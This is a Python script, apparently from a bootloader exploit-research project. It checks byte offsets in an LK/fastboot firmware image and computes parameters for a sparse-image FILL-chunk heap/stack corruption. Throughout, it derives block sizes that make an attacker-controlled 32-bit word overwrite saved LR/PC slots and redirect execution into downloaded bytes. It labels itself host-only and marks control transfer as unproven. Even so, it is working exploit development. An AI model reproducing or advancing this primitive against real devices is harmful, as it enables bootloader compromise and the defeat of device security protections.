
import json, hashlib
LK_PATH = '../rea-analysis/lidar2022-lk-payload.bin'
LK_SHA256 = '6d71f9b522bf2954f3a57137c9f5e0a8fad081dd3e618ee36b280d820cb13e01'
OUT = 'generated/lidar-fill-chunk-write-primitive.json'
S = 0x41E51560
Z = 0x4845415C
R = 0x41E51580
SENTINEL = 0x41E3C7A8
BASE = 0x41E00000
CONTROL_SLOTS = {'irq_saved_pc': 0x41E66F80, 'allocator_saved_pc': 0x41E6710C, 'sparse_saved_lr': 0x41E67174, 'outer_saved_pc': 0x41E671AC, 'fastboot_saved_lr': 0x41E671DC}
blob = open(LK_PATH, 'rb').read()
assert hashlib.sha256(blob).hexdigest() == LK_SHA256, 'LK hash mismatch'
pins = []
def pin(addr, hexbytes, label):
    got = blob[addr-BASE:addr-BASE+len(hexbytes)//2].hex()
    assert got == hexbytes, 'PIN FAIL ' + label + ' at ' + hex(addr) + ': got ' + got
    pins.append({'label': label, 'addr': hex(addr), 'bytes': hexbytes})
pin(0x41E1E288, '1100000059000000a7ffffffe3000000', 'chunk jump table (0xcac1..0xcac4)')
pin(0x41E1E1F2, 'e16840203f3121f03f0100f0e5ff8346', 'memalign call site: r1=align64([r4,#0xc]); memalign(0x40,r1); fp=r0')
pin(0x41E1E244, '636907989842', 'chunk loop head: total_chunks=[r4,#0x14] vs counter (r4=member header)')
pin(0x41E1E24E, '6089', 'chunk_hdr_sz=ldrh [r4,#0xa]')
pin(0x41E1E258, 'e1687268', 'blk_sz=[r4,#0xc]; chunk_sz=[r6,#4]')
pin(0x41E1E270, '01fb02fa', 'sl=blk_sz*chunk_sz')
pin(0x41E1E274, 'bcf1030f', 'chunk_type index gate cmp.w ip,#3')
pin(0x41E1E298, 'b2685044824202d0', 'raw gate: total_sz==chunk_hdr_sz+sl')
pin(0x41E1E2F8, '6389b66804339e4202d0', 'fill gate: total_sz==chunk_hdr_sz+4')
pin(0x41E1E308, 'e6685046d7f80080d946314603f01efc', 'fill loads: r6=blk_sz; r0=sl; r8=[r7]=V; sb=fp; r1=r6; bl 0x41e21b54')
pin(0x41E1E318, '26f003010beb0103994502d049f8048bfae7', 'fill loop: end=fp+(r6&~3); str r8,[sb],#4')
pin(0x41E1E392, '0437', 'fill advance r7+=4')
pin(0x41E1E16C, 'a5fb0123784400f031fb2269e368a3fb02239f4208bf964202d2', 'partition-size gate umull blk_sz*total_blks vs partition size bhs')
pin(0x41E1E3B6, '584611b0bde8f04f00f024bf', 'sparse epilogue mov r0,fp; add sp,#0x44; pop.w {r4-r11,lr}; b.w 0x41e1f20a')

def align64(x):
    return (x + 0x3F) & ~0x3F
def extent_of(q):
    return ((q + 0x0C + 3) & ~3) + 0x40

slots = {}
for name, addr in CONTROL_SLOTS.items():
    d = addr - R
    e = {'addr': hex(addr), 'delta_from_R': hex(d), 'word_aligned': (d % 4 == 0)}
    if d % 4 == 0 and d >= 0:
        e['min_blk_sz_to_cover'] = hex(d + 4)
    slots[name] = e

candidates = []
for name in ['allocator_saved_pc', 'sparse_saved_lr', 'outer_saved_pc']:
    mb = int(slots[name]['min_blk_sz_to_cover'], 16)
    for blk in [mb, mb + 4]:
        q = align64(blk)
        ext = extent_of(q)
        H = S + ext
        fill_end = R + (blk & ~3)
        covered = [n for n, a in CONTROL_SLOTS.items() if R <= a < fill_end]
        candidates.append({'target_slot': name, 'blk_sz': hex(blk), 'q_memalign': hex(q), 'extent': hex(ext), 'split_header_H': hex(H), 'fill_range': [hex(R), hex(fill_end)], 'fill_covered_slots': covered, 'split_writes': {'H': hex(SENTINEL), 'H+4': hex(SENTINEL), 'H+8': hex(Z - ext)}, 'H_minus_fill_end': hex(H - fill_end), 'memalign_fits_forged_node': bool(ext <= Z)})

c15c00 = [c for c in candidates if c['q_memalign'] == '0x15c00']
assert c15c00, 'no candidate maps to q=0x15c00'
assert c15c00[0]['split_header_H'] == '0x41e671ac', 'H cross-check vs RCP-36 failed'
assert c15c00[0]['split_writes']['H+8'] == '0x4843e510', 'split remaining cross-check vs RCP-36 failed'
c15bc0 = [c for c in candidates if c['q_memalign'] == '0x15bc0']
assert c15bc0, 'no candidate maps to q=0x15bc0'
assert c15bc0[0]['split_header_H'] == '0x41e6716c', 'H cross-check vs RCP-36 q=0x15bc0 failed'
assert c15bc0[0]['split_writes']['H+8'] == '0x4843e550', 'split size cross-check vs RCP-36 q=0x15bc0 failed'

report = {'verifier': 'verify_lidar_fill_chunk_write_primitive.py', 'checkpoint': 'RCP-39', 'lk_sha256_pinned': LK_SHA256, 'host_only': True, 'device_operation': 'none attempted or authorized', 'physical_execution_proved': False, 'control_transfer_proved': False, 'device_probe_justified': False, 'byte_pins': pins, 'control_slots': slots, 'candidates': candidates, 'primitive_summary': 'FILL chunk (type 0xcac2) writes one attacker-controlled 32-bit word V=*(chunk+chunk_hdr_sz) repeatedly across [R, R+(blk_sz&~3)); blk_sz is the member-header u32 at +0xc; R is the memalign(0x40, align64(blk_sz)) return. Under the forged-free-node state the allocation overlaps live stack, so this in-bounds fill corrupts live saved-LR/PC slots with a payload-selected value.', 'v_classification': 'V is a full attacker-controlled 32-bit word: even -> ARM state at V&~1, odd -> Thumb state at V&~1 on LDM/pop interworking; V inside 0x44fff000..0x45000000 (download buffer) lands on attacker-downloaded bytes', 'open_items_I': ['callee 0x41e21b54 semantics (result used at 0x41e1e32a as sink-loop iteration count; consistent with division sl/blk_sz=chunk_sz)', 'sink pre-callback 0x41e18e84 behavior when r0=V (post-fill frame corruption forces partition ptr=V for blk_sz>=0x15bc0)', 'free wrapper 0x41e1eaa8 return mechanics and free(V) fake-metadata requirements (saved-fp slot 0x41e67170 inside fill range for blk_sz>=0x15bf4, so epilogue mov r0,fp loads r0=V)', 'partition-size gate: blk_sz*total_blks <= target partition size; total_blks attacker-controlled; partition size not yet extracted', 'whether execution reaches epilogue 0x41e1e3b6 after post-fill frame corruption (success and error paths both converge there per pinned branch structure; callee behavior unconfirmed)', 'irq_saved_pc 0x41e66f80 inside fill range for blk_sz>=0x15a04; IRQ frame liveness during sparse processing unknown'], 'verdict': 'FILL-WRITE PRIMITIVE CONFIRMED AS HOST ARITHMETIC ON PINNED BYTES; control transfer UNPROVEN pending callee analysis and emulation'}
with open(OUT, 'w') as f:
    json.dump(report, f, indent=2)
print('pins_ok: ' + str(len(pins)))
print('min_blk_sz: ' + str({k: v.get('min_blk_sz_to_cover') for k, v in slots.items()}))
for c in candidates:
    print('cand ' + c['target_slot'] + ' blk=' + c['blk_sz'] + ' q=' + c['q_memalign'] + ' H=' + c['split_header_H'] + ' fill_end=' + c['fill_range'][1] + ' covered=' + ','.join(c['fill_covered_slots']) + ' H-fill_end=' + c['H_minus_fill_end'])
print('LIDAR_FILL_WRITE_PRIMITIVE_PASS')
